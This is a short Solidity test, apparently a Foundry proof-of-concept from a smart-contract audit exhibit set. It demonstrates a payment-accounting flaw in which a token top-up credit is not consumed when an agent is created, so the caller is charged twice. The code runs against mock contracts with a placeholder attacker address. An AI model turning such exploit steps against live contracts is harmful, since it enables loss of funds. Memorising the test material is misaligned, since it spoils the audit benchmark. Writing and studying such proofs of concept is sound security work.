// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9101_L09_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        uint256 balBefore = mockToken.balanceOf(ATTACKER);

        // Pre-credit via userTopUp at stale cost
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Consume credit via createAgentWithToken
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken));

        uint256 paid = balBefore - mockToken.balanceOf(ATTACKER);

        // Harmful outcome: attacker should only pay 100e18 total (topup consumed by creation)
        assertEq(paid, 100e18, "topup credit not consumed - attacker paid twice");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
